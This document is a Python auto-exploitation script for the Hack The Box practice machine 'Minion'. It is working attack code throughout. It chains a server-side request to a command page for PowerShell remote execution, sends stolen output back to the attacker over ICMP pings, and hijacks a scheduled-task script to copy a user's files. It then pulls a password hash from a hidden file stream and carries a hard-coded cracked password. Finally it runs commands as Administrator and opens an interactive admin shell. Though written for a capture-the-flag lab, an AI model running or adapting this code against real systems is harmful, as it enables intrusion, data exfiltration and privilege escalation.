#!/usr/bin/env python3
"""
HTB: Minion — Auto-pwn script
-------------------------------
Usage:
  sudo python3 minion_pwn.py [VICTIM_IP] [YOUR_IP]

Example:
  sudo python3 minion_pwn.py 10.129.6.23 10.10.14.159
"""

import sys
import base64
import time
import threading
import requests
from urllib.parse import quote
from cmd import Cmd

try:
    from scapy.all import sniff, Raw
except ImportError:
    print("[!] Scapy not installed. Run: pip install scapy")
    sys.exit(1)

# ─── Config ────────────────────────────────────────────────────────────────────

VICTIM = sys.argv[1] if len(sys.argv) > 1 else "10.129.6.23"
MY_IP  = sys.argv[2] if len(sys.argv) > 2 else "10.10.14.159"
PORT   = 62696
IFACE  = "tun0"

# ─── ICMP collector ────────────────────────────────────────────────────────────

icmp_buffer = []
icmp_lock   = threading.Lock()
icmp_event  = threading.Event()

def handle_icmp(pkt):
    if Raw in pkt:
        with icmp_lock:
            icmp_buffer.append(pkt[Raw].load.decode(errors="replace"))
        icmp_event.set()

def start_sniffer():
    t = threading.Thread(
        target=sniff,
        kwargs=dict(filter=f"icmp and src {VICTIM}", iface=IFACE, prn=handle_icmp),
        daemon=True
    )
    t.start()

def collect_output(wait=8.0) -> str:
    icmp_event.wait(timeout=wait)
    time.sleep(2.5)
    with icmp_lock:
        result = "".join(icmp_buffer)
        icmp_buffer.clear()
    icmp_event.clear()
    return result.strip()

# ─── Core send functions ───────────────────────────────────────────────────────

def _fire(ps_command: str):
    """Encode a PowerShell string and send it through test.asp -> cmd.aspx"""
    enc = quote(quote(base64.b64encode(ps_command.encode("utf-16le")).decode()))
    url = (
        f"http://{VICTIM}:{PORT}/test.asp"
        f"?u=http://127.0.0.1:80/cmd.aspx"
        f"?xcmd=powershell+-enc+{enc}"
    )
    try:
        requests.get(url, timeout=30)
    except requests.exceptions.RequestException:
        pass

def _icmp_wrapper(inner_command: str) -> str:
    """
    Wrap any PowerShell expression so its output is sent back over ICMP.
    inner_command: a PS expression whose stdout we want back.
    """
    return (
        f"$r=[System.Text.Encoding]::ASCII.GetBytes(({inner_command}|out-string 2>&1));"
        f"$ping=New-Object System.Net.NetworkInformation.Ping;"
        f"$opts=New-Object System.Net.NetworkInformation.PingOptions;"
        f"$opts.DontFragment=$true;$i=0;$s=1000;"
        f"while($i -lt $r.length){{$ping.send('{MY_IP}',5000,$r[$i..($i+$s)],$opts);$i=$i+$s}}"
    )

def _admin_wrapper(inner_command: str, password: str) -> str:
    """
    Wrap any PowerShell expression to run as Administrator via Invoke-Command,
    with output sent back over ICMP.
    """
    # Escape single quotes inside inner_command for the scriptblock string
    escaped = inner_command.replace("'", "''")
    return (
        f"$pass='{password}'|ConvertTo-SecureString -AsPlainText -Force;"
        f"$cred=New-Object System.Management.Automation.PSCredential('minion\\administrator',$pass);"
        f"$result=invoke-command -computername localhost -credential $cred "
        f"-scriptblock {{iex '{escaped}'}}|out-string 2>&1;"
        f"$r=[System.Text.Encoding]::ASCII.GetBytes($result);"
        f"$ping=New-Object System.Net.NetworkInformation.Ping;"
        f"$opts=New-Object System.Net.NetworkInformation.PingOptions;"
        f"$opts.DontFragment=$true;$i=0;$s=1000;"
        f"while($i -lt $r.length){{$ping.send('{MY_IP}',5000,$r[$i..($i+$s)],$opts);$i=$i+$s}}"
    )

def run(command: str, wait=8.0) -> str:
    """Run as defaultapppool, get output back over ICMP."""
    icmp_event.clear()
    with icmp_lock:
        icmp_buffer.clear()
    _fire(_icmp_wrapper(command))
    return collect_output(wait)

def run_admin(command: str, password: str, wait=12.0) -> str:
    """Run as Administrator, get output back over ICMP."""
    icmp_event.clear()
    with icmp_lock:
        icmp_buffer.clear()
    _fire(_admin_wrapper(command, password))
    return collect_output(wait)

# ─── Exploit steps ─────────────────────────────────────────────────────────────

def step_get_user_flag():
    print("\n[*] Step 1 — Hijacking c.ps1 to copy decoder's desktop")

    # Backup original
    run("copy C:\\sysadmscripts\\c.ps1 C:\\sysadmscripts\\c.ps1.bak")
    time.sleep(1)

    # Overwrite c.ps1 with our copy command
    _fire("Set-Content C:\\sysadmscripts\\c.ps1 'copy C:\\users\\decoder.minion\\desktop\\* C:\\programdata\\'")
    time.sleep(1)

    print("[*] Waiting for scheduled task to fire (up to 6 min)...")
    print("    Checking log.txt size every 30s...\n")

    deadline   = time.time() + 400
    last_size  = None

    while time.time() < deadline:
        size_out = run("(Get-Item C:\\windows\\temp\\log.txt).length", wait=6)
        current  = size_out.strip()
        if current and current != last_size and last_size is not None:
            print(f"\n[+] Scheduled task fired! (log.txt changed to {current} bytes)")
            break
        last_size = current
        print(f"    log.txt size: {current} — waiting 30s...")
        time.sleep(30)
    else:
        print("[!] Timed out. The task may not have run yet.")
        return None

    time.sleep(3)
    flag = run("type C:\\programdata\\user.txt", wait=6)
    if flag and len(flag) > 10:
        print(f"\n[+] USER FLAG: {flag.strip()}")
        return flag.strip()

    print("[!] Could not read user.txt")
    return None

def step_get_password():
    print("\n[*] Step 2 — Extracting password from backup.zip ADS")

    # Extract the zip (PowerShell 4 compatible)
    _fire(
        "Add-Type -AssemblyName System.IO.Compression.FileSystem;"
        "[System.IO.Compression.ZipFile]::ExtractToDirectory("
        "'C:\\programdata\\backup.zip','C:\\programdata\\')"
    )
    time.sleep(3)

    password_hash = run("Get-Content C:\\programdata\\backup.zip -Stream pass", wait=6)
    password_hash = password_hash.strip()

    if not password_hash:
        print("[!] Couldn't read ADS stream.")
        return input("    Enter password manually: ").strip()

    print(f"[+] Hash from ADS: {password_hash}")

    known = {"28a5d1e0c15af9f8fce7db65d75bbf17": "1234test"}
    password = known.get(password_hash.lower())
    if password:
        print(f"[+] Password (pre-cracked): {password}")
    else:
        print(f"[!] Unknown hash — drop it into https://crackstation.net")
        password = input("    Enter cracked password: ").strip()

    return password

def step_get_root_flag(password: str):
    print("\n[*] Step 3 — Running root.exe as Administrator")

    # Mount the share
    out = run(f"net use \\\\localhost\\c$ /u:minion\\administrator {password}", wait=8)
    if out:
        print(f"    net use: {out.strip()}")

    # Run root.exe from the correct directory
    flag = run_admin(
        "Set-Location C:\\users\\administrator\\desktop; .\\root.exe",
        password=password,
        wait=15
    )

    if flag and len(flag) > 10:
        print(f"\n[+] ROOT FLAG: {flag.strip()}")
        return flag.strip()

    print("[!] Could not get root flag")
    return None

# ─── Interactive admin shell ────────────────────────────────────────────────────

class AdminShell(Cmd):
    prompt = "\n\033[91mminion(admin)>\033[0m "

    def __init__(self, password):
        super().__init__()
        self.password = password

    def default(self, args):
        if not args.strip():
            return
        output = run_admin(args, password=self.password, wait=12)
        print(output if output else "(no output)")

    def do_exit(self, _):
        print("[*] Exiting.")
        return True

    def do_EOF(self, _):
        print()
        return True

# ─── Main ──────────────────────────────────────────────────────────────────────

def banner():
    print("""\033[91m
  __  __ _       _             ____
 |  \\/  (_)_ __ (_) ___  _ __ |  _ \\ __      ___ __
 | |\\/| | | '_ \\| |/ _ \\| '_ \\| |_) |\\ \\ /\\ / / '_ \\
 | |  | | | | | | | (_) | | | |  __/  \\ V  V /| | | |
 |_|  |_|_|_| |_|_|\\___/|_| |_|_|      \\_/\\_/ |_| |_|
\033[0m
  HTB Auto-Pwn  |  Victim: {v}  |  My IP: {m}
  ─────────────────────────────────────────────────────
""".format(v=VICTIM, m=MY_IP))

def main():
    banner()
    start_sniffer()
    print(f"[*] ICMP sniffer started on {IFACE}")

    # Verify RCE
    print("[*] Verifying RCE...")
    whoami = run("whoami", wait=8)
    if whoami:
        print(f"[+] RCE confirmed — running as: {whoami.strip()}")
    else:
        print("[!] No ICMP response. Make sure you ran with sudo and IPs are correct.")
        sys.exit(1)

    user_flag = step_get_user_flag()
    password  = step_get_password()
    root_flag = step_get_root_flag(password)

    print("\n" + "─"*50)
    print("  LOOT")
    print("─"*50)
    print(f"  user.txt : {user_flag or '???'}")
    print(f"  root.txt : {root_flag or '???'}")
    print("─"*50)

    print("\n[*] Dropping into interactive Administrator shell.")
    print("    Type 'exit' or Ctrl-D to quit.\n")
    try:
        AdminShell(password).cmdloop()
    except KeyboardInterrupt:
        print("\n[*] Interrupted.")

if __name__ == "__main__":
    main()
